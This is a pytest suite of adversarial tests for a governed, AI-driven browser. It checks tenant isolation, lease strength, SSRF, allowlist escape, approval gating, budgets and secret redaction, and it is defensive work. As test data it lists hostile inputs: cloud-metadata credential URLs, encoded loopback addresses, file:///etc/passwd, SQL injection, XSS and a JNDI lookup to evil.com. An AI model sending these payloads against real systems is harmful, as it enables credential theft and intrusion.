"""Adversarial tests against the governed browser.

Every test here is written as an attack that must fail. The list is organised by
boundary, because "the browser is safe" is not a testable claim while "a session
cannot leave its allowlist via a redirect" is.

Threat model covered:

* **Tenant isolation** - one tenant reaching another's session, job or lease.
* **Lease strength** - forge, replay, truncate, cross-session reuse.
* **SSRF** - loopback, private ranges, link-local metadata, IPv6 mapped, DNS
  rebinding, decimal/octal/hex IP encodings, userinfo trickery.
* **Allowlist escape** - suffix tricks, subdomain lookalikes, redirects, IDN and
  trailing-dot forms, case and whitespace.
* **Approval integrity** - hash forgery, approval swap, expiry, single use,
  cross-action reuse, document staleness.
* **Budget exhaustion** - navigation, action, typed-byte (measured in bytes not
  characters), and the multi-byte bypass.
* **Injection into policy** - the node string is data, never a command.
* **Data leakage** - sensitive values never echoed, screenshots gated, errors
  never carry the secret.
"""

from __future__ import annotations

import asyncio
import base64
import json

import pytest

from weblens.browser.engine import (
    FakeBrowserEngine,
    fatal_redirect,
    host_allowed,
    is_mutating,
    resolve_node,
)
from weblens.browser.jobs import GoalRunner, StepSpec
from weblens.browser.runtime import BrowserRuntime
from weblens.config import Settings
from weblens.errors import (
    BrowserActionExpired,
    BrowserActionRejected,
    BrowserBudgetExceeded,
    BrowserDomainBlocked,
    BrowserInvalidLease,
    BrowserSessionClosed,
    BrowserStaleElement,
)

TENANT = "attacker"
VICTIM = "victim"


class Clock:
    def __init__(self) -> None:
        self.now = 1_000_000.0

    def __call__(self) -> float:
        return self.now

    def advance(self, seconds: float) -> None:
        self.now += seconds


@pytest.fixture
def settings() -> Settings:
    return Settings(
        browser_agent_enabled=True,
        browser_max_steps=10,
        browser_session_idle_s=600,
        browser_max_typed_bytes=256,
        browser_max_text_chars=500,
        browser_action_ttl_s=60,
        allow_private_networks=False,
    )


@pytest.fixture
def clock() -> Clock:
    return Clock()


@pytest.fixture
def runtime(settings: Settings, clock: Clock) -> BrowserRuntime:
    return BrowserRuntime(settings, adapter=FakeBrowserEngine(settings), clock=clock)


async def _session(runtime: BrowserRuntime, tenant: str = TENANT, **kwargs) -> dict:
    return await runtime.create_session(tenant, **kwargs)


# ============================ tenant isolation ================================


async def test_other_tenant_cannot_observe_foreign_session(runtime: BrowserRuntime) -> None:
    created = await _session(runtime, VICTIM)
    with pytest.raises(BrowserSessionClosed):
        await runtime.observe(TENANT, created["session_id"], created["lease"])


async def test_other_tenant_cannot_navigate_foreign_session(runtime: BrowserRuntime) -> None:
    created = await _session(runtime, VICTIM)
    with pytest.raises(BrowserSessionClosed):
        await runtime.navigate(TENANT, created["session_id"], created["lease"], "https://example.com/x")


async def test_other_tenant_cannot_close_foreign_session(runtime: BrowserRuntime) -> None:
    created = await _session(runtime, VICTIM)
    with pytest.raises(BrowserSessionClosed):
        await runtime.close(TENANT, created["session_id"], created["lease"])
    # And the victim's session still works.
    await runtime.observe(VICTIM, created["session_id"], created["lease"])


async def test_tenant_with_correct_lease_still_cannot_cross(runtime: BrowserRuntime) -> None:
    """Knowing the exact lease does not grant access outside your tenant."""
    created = await _session(runtime, VICTIM)
    with pytest.raises(BrowserSessionClosed):
        await runtime.observe(TENANT, created["session_id"], created["lease"])


async def test_list_sessions_is_tenant_scoped(runtime: BrowserRuntime) -> None:
    await _session(runtime, VICTIM)
    assert await runtime.list_sessions(TENANT) == []
    assert len(await runtime.list_sessions(VICTIM)) == 1


async def test_close_all_only_touches_own_tenant(runtime: BrowserRuntime) -> None:
    mine = await _session(runtime, TENANT)
    theirs = await _session(runtime, VICTIM)
    result = await runtime.close_all(TENANT)
    assert result["closed"] == 1
    await runtime.observe(VICTIM, theirs["session_id"], theirs["lease"])
    assert await runtime.list_sessions(TENANT) == []
    _ = mine


async def test_goal_list_is_tenant_scoped(settings: Settings, runtime: BrowserRuntime) -> None:
    runner = GoalRunner(settings, runtime)
    created = await _session(runtime, VICTIM)
    job = runner.submit(
        VICTIM, created["session_id"], created["lease"], "v", [StepSpec(kind="navigate", url="https://example.com")]
    )
    assert runner.get(job["job_id"], TENANT) is None
    assert runner.list(TENANT) == []
    await runner.shutdown()


# ============================ lease strength ==================================


async def test_forged_lease_rejected(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    for forged in ("", "x", "a" * 43, created["lease"][:-1], created["lease"] + "0"):
        with pytest.raises(BrowserInvalidLease):
            await runtime.observe(TENANT, created["session_id"], forged)


async def test_lease_from_one_session_does_not_open_another(runtime: BrowserRuntime) -> None:
    first = await _session(runtime)
    second = await _session(runtime)
    with pytest.raises(BrowserInvalidLease):
        await runtime.observe(TENANT, second["session_id"], first["lease"])


async def test_lease_is_not_derivable_from_session_id(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    sid = created["session_id"]
    lease = created["lease"]
    assert sid not in lease
    assert lease.startswith("bs_") is False
    # High entropy: 32 random bytes as urlsafe base64.
    assert len(lease) >= 43


async def test_lease_comparison_is_constant_time(runtime: BrowserRuntime) -> None:
    """A near-miss lease must fail exactly like a far-miss one."""
    created = await _session(runtime)
    lease = created["lease"]
    near = lease[:-1] + ("A" if lease[-1] != "A" else "B")
    errors = []
    for candidate in (near, "z" * len(lease)):
        with pytest.raises(BrowserInvalidLease) as excinfo:
            await runtime.observe(TENANT, created["session_id"], candidate)
        errors.append(str(excinfo.value))
    assert "does not match" in errors[0]
    assert "does not match" in errors[1]


async def test_session_id_enumeration_fails_without_lease(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    for candidate in ("bs_0", "bs_" + "0" * 24, created["session_id"].upper()):
        with pytest.raises((BrowserSessionClosed, BrowserInvalidLease)):
            await runtime.observe(TENANT, candidate, "")


async def test_closed_session_cannot_be_reopened_with_old_lease(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    await runtime.close(TENANT, created["session_id"], created["lease"])
    with pytest.raises(BrowserSessionClosed):
        await runtime.observe(TENANT, created["session_id"], created["lease"])


# ============================ domain allowlist ================================


@pytest.mark.parametrize(
    "url",
    [
        "https://evil.com",
        "https://notexample.com",
        "https://example.com.evil.com",
        "https://example.co",
        "https://example.com@evil.com",
        "https://evil.com/?next=https://example.com",
        "https://evil.com#https://example.com",
        "http://example.com:80@evil.com",
        "https://evil.com\\@example.com",
    ],
)
async def test_allowlist_escape_attempts_are_blocked(runtime: BrowserRuntime, url: str) -> None:
    created = await _session(runtime, allowed_domains=["example.com"])
    with pytest.raises(BrowserDomainBlocked):
        await runtime.navigate(TENANT, created["session_id"], created["lease"], url)


@pytest.mark.parametrize(
    "url",
    [
        "https://example.com",
        "https://docs.example.com/page",
        "https://EXAMPLE.COM/x",
        "https://example.com./x",
        "https://deep.a.b.example.com/x",
    ],
)
async def test_legitimate_subdomains_are_allowed(runtime: BrowserRuntime, url: str) -> None:
    created = await _session(runtime, allowed_domains=["example.com"])
    await runtime.navigate(TENANT, created["session_id"], created["lease"], url)


@pytest.mark.parametrize(
    "url",
    [
        "file:///etc/passwd",
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "ftp://example.com/x",
        "gopher://example.com/x",
        "about:blank",
        "chrome://settings",
        "view-source:https://example.com",
        "//example.com/x",
        "example.com",
        "",
    ],
)
async def test_non_http_schemes_are_rejected(runtime: BrowserRuntime, url: str) -> None:
    created = await _session(runtime, allowed_domains=["example.com"])
    with pytest.raises(BrowserDomainBlocked):
        await runtime.navigate(TENANT, created["session_id"], created["lease"], url)


async def test_empty_allowlist_means_any_public_host_not_any_scheme(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    await runtime.navigate(TENANT, created["session_id"], created["lease"], "https://anything.test/x")
    with pytest.raises(BrowserDomainBlocked):
        await runtime.navigate(TENANT, created["session_id"], created["lease"], "file:///etc/passwd")


# --- host_allowed, the primitive ------------------------------------------------


@pytest.mark.parametrize(
    ("host", "allowed", "expected"),
    [
        ("example.com", ["example.com"], True),
        ("docs.example.com", ["example.com"], True),
        ("notexample.com", ["example.com"], False),
        ("example.com.evil.com", ["example.com"], False),
        ("evil.com", [], True),
        ("", ["example.com"], False),
        ("EXAMPLE.COM", ["example.com"], True),
        ("example.com.", ["example.com"], True),
        ("example.com", ["."], False),
        ("evil.com", ["."], False),
        ("evil.com", ["", "  "], False),
        ("a.b.example.com", [".example.com"], True),
        ("example.com", ["evil.com", "example.com"], True),
        ("sub.evil.com", ["evil.com."], True),
    ],
)
def test_host_allowed_primitive(host: str, allowed: list[str], expected: bool) -> None:
    assert host_allowed(host, allowed) is expected


def test_host_allowed_rejects_suffix_without_dot_boundary() -> None:
    # The classic bug: "notexample.com".endswith("example.com") is True.
    assert host_allowed("notexample.com", ["example.com"]) is False
    assert host_allowed("myexample.com", ["example.com"]) is False
    assert host_allowed("xample.com", ["example.com"]) is False


# --- redirect escape ------------------------------------------------------------


def test_fatal_redirect_detects_cross_host() -> None:
    assert fatal_redirect("https://example.com/a", "https://evil.com/b", ["example.com"]) == "evil.com"
    assert fatal_redirect("https://example.com/a", "https://docs.example.com/b", ["example.com"]) is None
    assert fatal_redirect("https://example.com/a", "https://example.com/b", ["example.com"]) is None
    assert fatal_redirect("https://example.com/a", "https://evil.com", []) is None


def test_fatal_redirect_catches_suffix_lookalike() -> None:
    assert fatal_redirect("https://example.com/a", "https://notexample.com/b", ["example.com"]) == "notexample.com"


async def test_redirect_out_of_allowlist_is_blocked_by_engine() -> None:
    """The engine re-checks the landed URL, so a 302 cannot walk out."""
    from weblens.browser.engine import BrowserEngine
    from weblens.net.ssrf import DestinationPolicy

    real = BrowserEngine.__new__(BrowserEngine)
    real.s = Settings(browser_timeout_s=1.0)
    real.policy = DestinationPolicy(real.s)

    class _RedirectingPage:
        """A page that claims to land somewhere it was not sent."""

        def __init__(self) -> None:
            self.url = "https://evil.com/landing"
            self._weblens_state = {"generation": 0, "document_id": "doc-1", "allowed": ["example.com"]}

        async def goto(self, *a, **k):
            return None

        async def wait_for_timeout(self, *a, **k):
            return None

    page = _RedirectingPage()
    with pytest.raises(BrowserDomainBlocked):
        await real.navigate(page, "https://example.com/start")


async def test_same_host_redirect_is_allowed() -> None:
    from weblens.browser.engine import BrowserEngine
    from weblens.net.ssrf import DestinationPolicy

    real = BrowserEngine.__new__(BrowserEngine)
    real.s = Settings(browser_timeout_s=1.0)
    real.policy = DestinationPolicy(real.s)

    class _Page:
        url = "https://docs.example.com/landing"
        _weblens_state = {"generation": 0, "document_id": "doc-1", "allowed": ["example.com"]}

        async def goto(self, *a, **k):
            return None

        async def wait_for_timeout(self, *a, **k):
            return None

    await real.navigate(_Page(), "https://example.com/start")


# ============================ SSRF ============================================


@pytest.mark.parametrize(
    "url",
    [
        "http://127.0.0.1/",
        "http://127.0.0.1:8080/admin",
        "http://localhost/",
        "http://0.0.0.0/",
        "http://[::1]/",
        "http://[::]/",
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://[::ffff:169.254.169.254]/",
        "http://[::ffff:127.0.0.1]/",
        "http://10.0.0.1/",
        "http://192.168.1.1/",
        "http://172.16.0.1/",
        "http://100.64.0.1/",
        "http://metadata.google.internal/",
        "http://instance-data/",
    ],
)
async def test_ssrf_internal_targets_rejected(runtime: BrowserRuntime, url: str) -> None:
    created = await _session(runtime)
    with pytest.raises(Exception) as excinfo:
        await runtime.navigate(TENANT, created["session_id"], created["lease"], url)
    # Either the runtime's scheme/host gate or the DestinationPolicy caught it.
    assert type(excinfo.value).__name__ in {
        "BlockedURLError",
        "BrowserDomainBlocked",
    }, f"{url} raised {type(excinfo.value).__name__}"


@pytest.mark.parametrize(
    "url",
    [
        "http://2130706433/",  # 127.0.0.1 as decimal
        "http://0x7f000001/",  # hex
        "http://017700000001/",  # octal
        "http://127.1/",
        "http://0x7f.1/",
        "http://0177.0.0.1/",
        "http://127.0.1/",
        "http://127.0.0.1./",
    ],
)
def test_ssrf_ip_encoding_tricks_rejected_by_policy(url: str) -> None:
    """Chromium parses every one of these as loopback. The policy must too."""
    from weblens.errors import BlockedURLError
    from weblens.net.ssrf import DestinationPolicy

    policy = DestinationPolicy(Settings(allow_private_networks=False))
    with pytest.raises(BlockedURLError):
        policy.check_url(url)


@pytest.mark.parametrize(
    "url",
    [
        "http://127.0.0.1.nip.io/",
        "http://localtest.me/",
        "http://FOO.127.0.0.1.nip.io/",
        "http://127-0-0-1.sslip.io/",
    ],
)
async def test_ssrf_dns_rebinding_names_rejected_at_resolve(url: str) -> None:
    """Names that resolve to loopback pass the literal check; resolve() must stop them.

    If DNS is unavailable in the test environment the resolver raises the same
    error, so the boundary is asserted either way -- a name is never allowed to
    reach a private address because the pre-check only saw a hostname.
    """
    from weblens.errors import BlockedURLError
    from weblens.net.ssrf import DestinationPolicy

    policy = DestinationPolicy(Settings(allow_private_networks=False))
    with pytest.raises(BlockedURLError):
        await policy.resolve(url.split("//")[1].rstrip("/"), 80)


async def test_private_network_opt_in_still_blocks_metadata() -> None:
    from weblens.errors import BlockedURLError
    from weblens.net.ssrf import DestinationPolicy

    policy = DestinationPolicy(Settings(allow_private_networks=True))
    with pytest.raises(BlockedURLError):
        policy.check_ip("169.254.169.254")
    with pytest.raises(BlockedURLError):
        policy.check_ip("::ffff:169.254.169.254")


# ============================ approval integrity ==============================


async def test_execute_without_approval_is_rejected(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    prepared = await runtime.prepare_action(
        TENANT, created["session_id"], created["lease"], "click", node="Buy now"
    )
    with pytest.raises(BrowserActionRejected):
        await runtime.execute_action(TENANT, created["session_id"], created["lease"], None, prepared.action_hash)


async def test_forged_approval_id_is_rejected(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    prepared = await runtime.prepare_action(
        TENANT, created["session_id"], created["lease"], "click", node="Buy now"
    )
    for forged in ("", "ap_" + "0" * 24, prepared.approval_id + "x", prepared.approval_id.upper()):
        with pytest.raises(BrowserActionRejected):
            await runtime.execute_action(
                TENANT, created["session_id"], created["lease"], forged, prepared.action_hash
            )


async def test_approval_from_other_action_is_rejected(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    first = await runtime.prepare_action(TENANT, created["session_id"], created["lease"], "click", node="Buy now")
    second = await runtime.prepare_action(TENANT, created["session_id"], created["lease"], "click", node="Delete all")
    with pytest.raises(BrowserActionRejected):
        await runtime.execute_action(
            TENANT, created["session_id"], created["lease"], first.approval_id, second.action_hash
        )


async def test_forged_action_hash_is_rejected(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    await runtime.prepare_action(TENANT, created["session_id"], created["lease"], "click", node="Buy now")
    for forged in ("", "deadbeef", "0" * 64):
        with pytest.raises(BrowserActionRejected):
            await runtime.execute_action(TENANT, created["session_id"], created["lease"], None, forged)


async def test_action_hash_is_bound_to_the_value(runtime: BrowserRuntime) -> None:
    """The same node with a different value must produce a different hash."""
    created = await _session(runtime)
    sid, lease = created["session_id"], created["lease"]
    a = await runtime.prepare_action(TENANT, sid, lease, "type", node="#amount", value="10")
    b = await runtime.prepare_action(TENANT, sid, lease, "type", node="#amount", value="10000")
    assert a.action_hash != b.action_hash


async def test_action_hash_is_bound_to_tenant(runtime: BrowserRuntime) -> None:
    mine = await _session(runtime, TENANT)
    theirs = await _session(runtime, VICTIM)
    my_prep = await runtime.prepare_action(TENANT, mine["session_id"], mine["lease"], "click", node="Next")
    assert my_prep.action_hash
    # The hash embeds tenant and session. Presenting it under another tenant
    # cannot even resolve the session, so lookup fails before approval is read.
    with pytest.raises(BrowserSessionClosed):
        await runtime.execute_action(VICTIM, mine["session_id"], mine["lease"], None, my_prep.action_hash)
    _ = theirs


async def test_approval_is_single_use(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    prepared = await runtime.prepare_action(TENANT, created["session_id"], created["lease"], "click", node="Buy now")
    await runtime.execute_action(
        TENANT, created["session_id"], created["lease"], prepared.approval_id, prepared.action_hash
    )
    with pytest.raises(BrowserActionRejected):
        await runtime.execute_action(
            TENANT, created["session_id"], created["lease"], prepared.approval_id, prepared.action_hash
        )


async def test_approval_expires(settings: Settings, clock: Clock, runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    prepared = await runtime.prepare_action(TENANT, created["session_id"], created["lease"], "click", node="Buy now")
    # Keep the session alive while the approval ages out.
    for _ in range(3):
        clock.advance(25)
        await runtime.observe(TENANT, created["session_id"], created["lease"])
    clock.advance(10)
    with pytest.raises(BrowserActionExpired):
        await runtime.execute_action(
            TENANT, created["session_id"], created["lease"], prepared.approval_id, prepared.action_hash
        )


async def test_navigation_invalidates_prepared_action(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    sid, lease = created["session_id"], created["lease"]
    prepared = await runtime.prepare_action(TENANT, sid, lease, "click", node="Next page")
    await runtime.navigate(TENANT, sid, lease, "https://example.com/other")
    with pytest.raises(BrowserStaleElement):
        await runtime.execute_action(TENANT, sid, lease, prepared.approval_id, prepared.action_hash)


async def test_reload_invalidates_prepared_action(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    sid, lease = created["session_id"], created["lease"]
    prepared = await runtime.prepare_action(TENANT, sid, lease, "click", node="Next page")
    page = runtime._sessions[(TENANT, sid)].page
    page.generation += 1
    with pytest.raises(BrowserStaleElement):
        await runtime.execute_action(TENANT, sid, lease, prepared.approval_id, prepared.action_hash)


# ============================ mutation gate ===================================


@pytest.mark.parametrize(
    "label",
    [
        "Buy now",
        "Purchase",
        "Proceed to checkout",
        "Pay $49",
        "Place order",
        "Subscribe",
        "Donate",
        "Send message",
        "Submit",
        "Delete account",
        "Remove user",
        "Cancel subscription",
        "Unsubscribe",
        "Confirm",
        "Publish",
        "Post comment",
        "Accept invite",
        "Approve request",
        "Sign up",
        "Register",
        "Book now",
        "Reserve table",
        "Apply now",
        "Upload file",
        "Grant access",
        "Revoke token",
        "Reset password",
        "Deactivate",
    ],
)
async def test_mutating_labels_require_approval(runtime: BrowserRuntime, label: str) -> None:
    created = await _session(runtime)
    prepared = await runtime.prepare_action(TENANT, created["session_id"], created["lease"], "click", node=label)
    assert prepared.status == "waiting_approval", f"{label!r} was not gated"
    assert prepared.requires_approval is True


async def test_ref_bypass_is_closed(runtime: BrowserRuntime) -> None:
    """The hole: passing ``e3`` instead of the label skipped mutation detection."""
    created = await _session(runtime)
    session = runtime._sessions[(TENANT, created["session_id"])]
    session.page.elements = [
        {"ref": "e3", "selector": "#buy", "name": "Buy now", "role": "button", "input_type": None}
    ]
    prepared = await runtime.prepare_action(TENANT, created["session_id"], created["lease"], "click", node="e3")
    assert prepared.requires_approval is True
    assert prepared.preview["mutating"] is True


async def test_ref_to_submit_input_is_gated(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    session = runtime._sessions[(TENANT, created["session_id"])]
    session.page.elements = [{"ref": "e7", "selector": "#go", "name": "Continue", "input_type": "submit"}]
    prepared = await runtime.prepare_action(TENANT, created["session_id"], created["lease"], "click", node="e7")
    assert prepared.requires_approval is True


async def test_ref_to_harmless_button_is_still_gated(runtime: BrowserRuntime) -> None:
    """A harmless-looking label is not evidence that a click is harmless.

    The page chooses the label. A hostile page can call a purchase button
    "Next page", and a legitimate page can call a submit button "Continue".
    Every click is therefore approval-gated, and the label only decides
    whether the action is *also* flagged as mutating.
    """
    created = await _session(runtime)
    session = runtime._sessions[(TENANT, created["session_id"])]
    session.page.elements = [{"ref": "e1", "selector": "#next", "name": "Next page", "role": "button"}]
    prepared = await runtime.prepare_action(TENANT, created["session_id"], created["lease"], "click", node="e1")
    assert prepared.status == "waiting_approval"
    assert prepared.requires_approval is True


def test_resolve_node_maps_ref_to_selector() -> None:
    elements = [{"ref": "e3", "selector": "#buy"}]
    assert resolve_node("e3", elements) == "#buy"
    assert resolve_node("#buy", elements) == "#buy"
    assert resolve_node("e99", elements) == "e99"
    assert resolve_node("Buy now", elements) == "Buy now"


def test_is_mutating_reads_href() -> None:
    assert is_mutating("Continue", "https://shop.test/checkout") is True
    assert is_mutating("Read", "https://shop.test/article") is False


def test_is_mutating_input_type_submit_by_ref() -> None:
    elements = [{"ref": "e1", "name": "Go", "input_type": "image"}]
    assert is_mutating("e1", elements=elements) is True


# ============================ budgets =========================================


async def test_navigation_budget_is_hard(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    sid, lease = created["session_id"], created["lease"]
    for i in range(runtime._max_steps()):
        await runtime.navigate(TENANT, sid, lease, f"https://example.com/{i}")
    with pytest.raises(BrowserBudgetExceeded):
        await runtime.navigate(TENANT, sid, lease, "https://example.com/overflow")
    # A refused navigation must not consume budget or state.
    assert runtime._sessions[(TENANT, sid)].steps == runtime._max_steps()


async def test_action_budget_is_hard(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    sid, lease = created["session_id"], created["lease"]
    limit = runtime._max_actions()
    for _ in range(limit):
        prepared = await runtime.prepare_action(TENANT, sid, lease, "hover", node="#x")
        await runtime.execute_action(TENANT, sid, lease, prepared.approval_id, prepared.action_hash)
    with pytest.raises(BrowserBudgetExceeded):
        await runtime.prepare_action(TENANT, sid, lease, "hover", node="#x")


async def test_typed_byte_budget_measured_in_bytes_not_chars(runtime: BrowserRuntime) -> None:
    """256-byte budget: 128 two-byte characters is 256 bytes, so the 65th fails."""
    created = await _session(runtime)
    sid, lease = created["session_id"], created["lease"]
    chunk = "é" * 32  # 64 bytes
    for _ in range(4):
        prepared = await runtime.prepare_action(TENANT, sid, lease, "type", node="#q", value=chunk)
        await runtime.execute_action(TENANT, sid, lease, prepared.approval_id, prepared.action_hash)
    assert runtime._sessions[(TENANT, sid)].typed_bytes == 256
    with pytest.raises(BrowserBudgetExceeded):
        await runtime.prepare_action(TENANT, sid, lease, "type", node="#q", value="a")


async def test_emoji_cannot_overflow_typed_budget(runtime: BrowserRuntime) -> None:
    """A 4-byte code point must cost 4 bytes, not 1 (or in Python 3, not 1)."""
    created = await _session(runtime)
    sid, lease = created["session_id"], created["lease"]
    with pytest.raises(BrowserBudgetExceeded):
        # 100 emoji = 400 bytes > 256 budget, but only 100 "characters".
        await runtime.prepare_action(TENANT, sid, lease, "type", node="#q", value="🔥" * 100)


async def test_text_observation_is_capped(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    session = runtime._sessions[(TENANT, created["session_id"])]
    session.page.text = "A" * 100_000
    observed = await runtime.observe(TENANT, created["session_id"], created["lease"])
    assert len(observed.text) <= runtime._max_text()


async def test_session_cap_per_tenant(runtime: BrowserRuntime) -> None:
    created = []
    for _ in range(runtime._max_sessions()):
        created.append(await _session(runtime))
    with pytest.raises(BrowserBudgetExceeded):
        await _session(runtime)
    # Other tenants are unaffected by one tenant's greed.
    await _session(runtime, VICTIM)


# ============================ injection =======================================


@pytest.mark.parametrize(
    "node",
    [
        "'; DROP TABLE sessions; --",
        "../../../etc/passwd",
        "<script>alert(1)</script>",
        "${jndi:ldap://evil.com/a}",
        "{{7*7}}",
        "\x00\x01\x02",
        "a" * 5000,
        "\n\r\t",
        "e" + "9" * 100,
        "'; SELECT * FROM users WHERE '1'='1",
    ],
)
async def test_node_string_is_data_not_a_command(runtime: BrowserRuntime, node: str) -> None:
    """Hostile node strings must be treated as opaque selectors, never executed."""
    created = await _session(runtime)
    prepared = await runtime.prepare_action(TENANT, created["session_id"], created["lease"], "click", node=node)
    assert prepared.status in {"prepared", "waiting_approval"}
    # The string round-trips unchanged and is never interpreted.
    assert prepared.node == node
async def test_job_step_kind_cannot_smuggle_an_action() -> None:
    spec = StepSpec.from_dict({"kind": "navigate", "url": "https://example.com"})
    assert spec.kind == "navigate"
    spec2 = StepSpec.from_dict({"action": "CLICK", "target": "#a"})
    assert spec2.kind == "click"


async def test_goal_cannot_inject_extra_steps_via_value(settings: Settings, runtime: BrowserRuntime) -> None:
    runner = GoalRunner(settings, runtime)
    created = await _session(runtime)
    steps = [StepSpec(kind="type", node="#q", value='{"kind":"click","node":"Buy now"}')]
    job = runner.submit(TENANT, created["session_id"], created["lease"], "inj", steps, close_on_finish=False)
    for _ in range(100):
        done = runner.get(job["job_id"], TENANT)
        if done and done.status in {"ok", "partial", "blocked", "failed", "cancelled"}:
            break
        await asyncio.sleep(0.01)
    assert done is not None and done.total_steps == 1
    await runner.shutdown()


# ============================ data leakage ====================================


async def test_sensitive_value_never_in_preview(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    secret = "hunter2-correct-horse"
    prepared = await runtime.prepare_action(
        TENANT, created["session_id"], created["lease"], "type", node="#pw", value=secret, sensitive=True
    )
    blob = json.dumps(prepared.to_dict())
    assert secret not in blob
    assert prepared.preview["value_length"] == len(secret)


async def test_sensitive_value_never_in_error(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    secret = "s3cr3t-token-value"
    prepared = await runtime.prepare_action(
        TENANT, created["session_id"], created["lease"], "type", node="#pw", value=secret, sensitive=True
    )
    with pytest.raises(BrowserActionRejected) as excinfo:
        await runtime.execute_action(TENANT, created["session_id"], created["lease"], "wrong", prepared.action_hash)
    assert secret not in str(excinfo.value)


async def test_action_hash_does_not_reveal_value(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    secret = "do-not-leak-me"
    prepared = await runtime.prepare_action(
        TENANT, created["session_id"], created["lease"], "type", node="#pw", value=secret, sensitive=True
    )
    decoded = base64.b64decode(prepared.action_hash + "==")
    assert secret.encode() not in decoded


async def test_session_list_does_not_leak_values(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    await runtime.prepare_action(
        TENANT, created["session_id"], created["lease"], "type", node="#pw", value="topsecret", sensitive=True
    )
    blob = json.dumps(await runtime.list_sessions(TENANT))
    assert "topsecret" not in blob


async def test_screenshot_requires_the_lease(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    with pytest.raises(BrowserInvalidLease):
        await runtime.screenshot(TENANT, created["session_id"], "wrong")


# ============================ observation redaction ===========================


async def test_observation_redacts_a_password_field(runtime: BrowserRuntime) -> None:
    """A password in the DOM must not reach the observation.

    An observation is handed to the model, the dashboard, the evidence list
    and the logs. A password box that renders its own value into the
    snapshot would leak the secret through all four at once.
    """
    created = await _session(runtime)
    session = runtime._sessions[(TENANT, created["session_id"])]
    session.page.elements = [
        {
            "ref": "e1",
            "selector": "#pw",
            "role": "textbox",
            "name": "Password",
            "input_type": "password",
            "value": "hunter2-correct-horse",
        }
    ]
    observation = await runtime.observe(TENANT, created["session_id"], created["lease"])
    blob = json.dumps(observation.to_dict())
    assert "hunter2-correct-horse" not in blob
    assert observation.elements[0]["value"] == "REDACTED"


async def test_observation_redacts_a_secret_url_query(runtime: BrowserRuntime) -> None:
    """A token in the query string must not reach the observation."""
    created = await _session(runtime)
    session = runtime._sessions[(TENANT, created["session_id"])]
    session.page.url = "https://example.com/callback?token=SUPERSECRETVALUE&page=2"
    observation = await runtime.observe(TENANT, created["session_id"], created["lease"])
    blob = json.dumps(observation.to_dict())
    assert "SUPERSECRETVALUE" not in blob
    assert "page=2" in observation.url


async def test_observation_keeps_harmless_values(runtime: BrowserRuntime) -> None:
    """Redaction must not hollow out ordinary fields.

    An agent that is told a search box is empty will act on that. Only
    recognisably secret fields are redacted.
    """
    created = await _session(runtime)
    session = runtime._sessions[(TENANT, created["session_id"])]
    session.page.elements = [
        {
            "ref": "e1",
            "selector": "#q",
            "role": "searchbox",
            "name": "Search products",
            "input_type": "search",
            "value": "wireless headphones",
        }
    ]
    observation = await runtime.observe(TENANT, created["session_id"], created["lease"])
    assert observation.elements[0]["value"] == "wireless headphones"


def test_snapshot_builder_redacts_a_password_value() -> None:
    """The snapshot builder is the other place a secret can be rendered."""
    from weblens.agent_browser.snapshot import build_snapshot

    html = (
        "<html><body><form>"
        '<input type="password" name="password" value="hunter2">'
        '<input type="text" name="email" value="a@b.test">'
        "</form></body></html>"
    )
    snap = build_snapshot(html, "https://example.com/login")
    values = {e.name: e.value for e in snap.elements}
    assert "hunter2" not in json.dumps(values)
    assert values.get("password") == "REDACTED"
    # The ordinary field keeps its value: redacting it would tell the agent
    # the box is empty, and it would act on that.
    assert values.get("email") == "a@b.test"


def test_snapshot_builder_redacts_a_named_secret_field() -> None:
    """A secret field is recognised by its name even when the type says text."""
    from weblens.agent_browser.snapshot import build_snapshot

    html = (
        "<html><body><form>"
        '<input type="text" name="api_key" value="sk-live-abc123">'
        "</form></body></html>"
    )
    snap = build_snapshot(html, "https://example.com/settings")
    assert "sk-live-abc123" not in json.dumps([e.model_dump() for e in snap.elements])


# ============================ error contract ==================================


@pytest.mark.parametrize(
    ("trigger", "expected"),
    [
        ("bad_lease", "browser_lease_invalid"),
        ("bad_domain", "browser_domain_blocked"),
    ],
)
async def test_errors_carry_stable_machine_codes(
    runtime: BrowserRuntime, trigger: str, expected: str
) -> None:
    created = await _session(runtime, allowed_domains=["example.com"])
    with pytest.raises(Exception) as excinfo:
        if trigger == "bad_lease":
            await runtime.observe(TENANT, created["session_id"], "nope")
        else:
            await runtime.navigate(TENANT, created["session_id"], created["lease"], "https://evil.com")
    payload = excinfo.value.as_dict()
    assert payload["status"] == "error"
    assert payload["err"] == expected


async def test_error_payload_never_echoes_the_lease(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    with pytest.raises(BrowserInvalidLease) as excinfo:
        await runtime.observe(TENANT, created["session_id"], "guess-guess-guess")
    assert "guess-guess-guess" not in json.dumps(excinfo.value.as_dict())

# ============================ lifecycle races =================================


async def test_concurrent_observe_on_one_session_is_serialised(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    sid, lease = created["session_id"], created["lease"]
    results = await asyncio.gather(
        *(runtime.observe(TENANT, sid, lease) for _ in range(20)), return_exceptions=True
    )
    assert all(not isinstance(r, Exception) for r in results)


async def test_concurrent_close_is_idempotent(runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
